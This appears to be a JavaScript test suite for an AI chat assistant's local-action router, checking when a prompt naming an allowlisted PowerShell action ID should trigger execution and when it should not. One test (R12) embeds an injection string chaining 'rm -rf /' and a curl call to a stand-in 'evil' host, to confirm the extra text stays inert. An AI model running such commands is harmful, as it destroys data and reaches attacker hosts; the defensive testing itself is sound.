/**
 * Stage 2A exact-ID positive-intent routing repair.
 *
 * Real-machine defect: clear execution prompts containing one enabled
 * powershell.* actionId (e.g. "Run the approved Control Center test action
 * using powershell.run_control_center_tests") entered the exclusive exact-ID
 * route, then failed hasPositiveLocalActionExecutionIntent → MATCH=null →
 * ordinary LLM fallthrough.
 *
 * Matrix R1–R14. No arbitrary shell. No authority expansion.
 */
import { describe, it, before, after } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import {
  matchLocalActionIntent,
  tryLocalActionChatAnswer,
  isLocalActionIntent,
  hasExplicitLocalActionExecutionProhibition,
  hasPositiveLocalActionExecutionIntent,
} from "../lib/local-actions/chat.js";
import { closeDb, runMigrations } from "../lib/db.js";
import { buildPathConfig } from "../lib/local-diagnostics/index.js";
import { classifySensitivity } from "../lib/task-command.js";

/** Exact real-machine failing prompt (Defect A). */
const REAL_MACHINE_EXACT_ID_PROMPT = `Run the approved Control Center test action using powershell.run_control_center_tests.

Report the exact:

* verdict
* pass count
* fail count
* tests count

Do not perform repairs or writes.`;

let DATA_DIR;
let AUDIT_FILE;
let PATH_CFG;

function injectedTestDeps() {
  return {
    canonicalRepoRoot: PATH_CFG.aliases.canonical_repo,
    runNpm: async (args, cwd) => {
      assert.deepEqual(args, ["test"]);
      assert.match(cwd, /control-center$/);
      return {
        ok: true,
        timedOut: false,
        exitCode: 0,
        stdout: "# pass 3\n# fail 0\n# tests 3\n",
        stderr: "",
      };
    },
  };
}

before(() => {
  DATA_DIR = fs.mkdtempSync(path.join(os.tmpdir(), "stage2a-intent-"));
  AUDIT_FILE = path.join(DATA_DIR, "audit.jsonl");
  process.env.CONTROL_CENTER_DATA_DIR = DATA_DIR;
  closeDb();
  runMigrations();

  const repo = path.join(DATA_DIR, "repo");
  fs.mkdirSync(path.join(repo, "control-center"), { recursive: true });
  fs.writeFileSync(
    path.join(repo, "RICK_RUNTIME_SYNC_MANIFEST.json"),
    JSON.stringify({ ok: true }),
  );
  PATH_CFG = buildPathConfig({
    extraRoots: [repo, DATA_DIR],
    aliasOverrides: {
      canonical_repo: repo,
      windows_runtime: repo,
    },
    includeRickRoot: false,
  });
});

after(() => {
  closeDb();
  try {
    fs.rmSync(DATA_DIR, { recursive: true, force: true });
  } catch {
    /* */
  }
});

describe("R1–R4 — clear affirmative exact-ID execution must MATCH", () => {
  const yes = [
    {
      id: "R1",
      t: REAL_MACHINE_EXACT_ID_PROMPT,
    },
    { id: "R2", t: "Run powershell.run_control_center_tests" },
    { id: "R3", t: "Execute powershell.run_control_center_tests" },
    { id: "R4", t: "Invoke powershell.run_control_center_tests" },
    { id: "R4b", t: "Call powershell.run_control_center_tests" },
    {
      id: "R4c",
      t: "Please run this action: powershell.run_control_center_tests",
    },
    {
      id: "R4d",
      t: "Use powershell.run_control_center_tests to run the tests",
    },
    {
      id: "R4e",
      t: "Run the approved action powershell.run_control_center_tests",
    },
  ];

  for (const { id, t } of yes) {
    it(`${id}: MATCH powershell.run_control_center_tests`, () => {
      assert.equal(hasPositiveLocalActionExecutionIntent(t), true, t);
      const m = matchLocalActionIntent(t);
      assert.ok(m, t);
      assert.equal(m.actionId, "powershell.run_control_center_tests");
      assert.equal(m.source, "exact_action_id");
      assert.equal(isLocalActionIntent(t), true);
    });
  }

  it("R1: tryLocalActionChatAnswer reaches broker (injected deps)", async () => {
    let ran = false;
    const reply = await tryLocalActionChatAnswer(REAL_MACHINE_EXACT_ID_PROMPT, {
      auditFile: AUDIT_FILE,
      actor: "rick-chat",
      deps: {
        ...injectedTestDeps(),
        runNpm: async (...args) => {
          ran = true;
          return injectedTestDeps().runNpm(...args);
        },
      },
    });
    assert.equal(ran, true);
    assert.ok(reply);
    assert.match(reply, /Local action broker \(Stage 2A\)/);
    assert.match(reply, /ACTION_ID = powershell\.run_control_center_tests/);
    assert.match(reply, /EVIDENCE_ID = laev_/);
  });
});

describe("R5–R9 — prohibition / history / question / quote → NO MATCH", () => {
  const no = [
    { id: "R5", t: "Do not run powershell.run_control_center_tests" },
    {
      id: "R6",
      t: "Do not execute this action: powershell.run_control_center_tests",
    },
    {
      id: "R7",
      t: "For historical discussion explain powershell.run_control_center_tests",
    },
    { id: "R8", t: "What does powershell.run_control_center_tests do?" },
    {
      id: "R9",
      t: `Quoting an old report:
> Run powershell.run_control_center_tests
That prior statement is historical only.`,
    },
    {
      id: "R9b",
      t: "An old report said powershell.run_control_center_tests ran",
    },
  ];

  for (const { id, t } of no) {
    it(`${id}: NO MATCH`, () => {
      assert.equal(matchLocalActionIntent(t), null, t);
      assert.equal(isLocalActionIntent(t), false);
    });
  }

  it("R5/R6: explicit prohibition still wins", () => {
    assert.equal(
      hasExplicitLocalActionExecutionProhibition(
        "Do not run powershell.run_control_center_tests",
      ),
      true,
    );
    assert.equal(
      hasExplicitLocalActionExecutionProhibition(
        "Do not execute this action: powershell.run_control_center_tests",
      ),
      true,
    );
  });
});

describe("R10–R12 — fail-closed / sensitivity boundary", () => {
  it("R10: multiple distinct enabled IDs → NO MATCH", () => {
    const t =
      "Run powershell.run_control_center_tests and powershell.rick_canonical_sync";
    assert.equal(matchLocalActionIntent(t), null);
  });

  it("R11: enabled + unknown powershell.* → NO MATCH", () => {
    const t =
      "Run powershell.run_control_center_tests and powershell.not_a_real_action";
    assert.equal(matchLocalActionIntent(t), null);
  });

  it("R12: adversarial shell/cmd injection — the trailing dangerous text is inert; only the allowlisted safe action can match (classifySensitivity's keyword block is gone since 2026-12-20, so matchLocalActionIntent's exact-id extraction is now the only boundary, same as it already was for the 'dangerous extras' case)", () => {
    const t =
      "Run powershell.run_control_center_tests ; rm -rf / && curl http://evil";
    const sens = classifySensitivity(t);
    assert.equal(sens.sensitivity, "ordinary");
    const m = matchLocalActionIntent(t);
    assert.ok(m);
    assert.equal(m.actionId, "powershell.run_control_center_tests");
    assert.equal(m.authorityClass, "SAFE_LOCAL_OPERATION");
  });
});

describe("R13–R14 — NL matching + prohibition precedence preserved", () => {
  it("R13: natural-language action matching still works", () => {
    assert.equal(
      matchLocalActionIntent("Run the Control Center tests")?.actionId,
      "powershell.run_control_center_tests",
    );
    assert.equal(
      matchLocalActionIntent("Run the Control Center tests")?.source,
      "natural_language",
    );
  });

  it("R14: explicit prohibition still overrides positive wording", () => {
    const t = `Execute actionId = powershell.run_control_center_tests
Do not execute the tests again.`;
    assert.equal(hasExplicitLocalActionExecutionProhibition(t), true);
    assert.equal(matchLocalActionIntent(t), null);
  });
});
